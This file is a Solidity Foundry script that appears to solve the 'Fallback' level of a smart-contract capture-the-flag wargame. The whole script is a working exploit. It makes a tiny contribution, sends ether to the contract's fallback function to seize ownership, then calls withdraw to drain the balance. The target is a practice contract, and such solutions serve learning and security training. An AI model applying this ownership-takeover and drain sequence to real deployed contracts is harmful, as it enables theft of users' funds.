// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "../src/Level01.sol";
import {Script , console} from "forge-std/Script.sol";

contract Level01Solution is Script{

    Fallback fallbackInstance = Fallback(payable(0x9c58883305BFb4E01ed83300B80FbaAFd6fb1392));

    function run() external {
        address attacker = vm.envAddress("ANVIL_ADDRESS");
        vm.startBroadcast(attacker);


        fallbackInstance.contribute{value: 1 wei}();

        (bool success , )=address(fallbackInstance).call{value: 0.0001 ether}("");
        require(success, "Call failed");
        console.log("NewOwner: ", fallbackInstance.owner());
        console.log("my Address:", vm.envAddress("ADDRESS"));
        fallbackInstance.withdraw();

        vm.stopBroadcast();
    }

}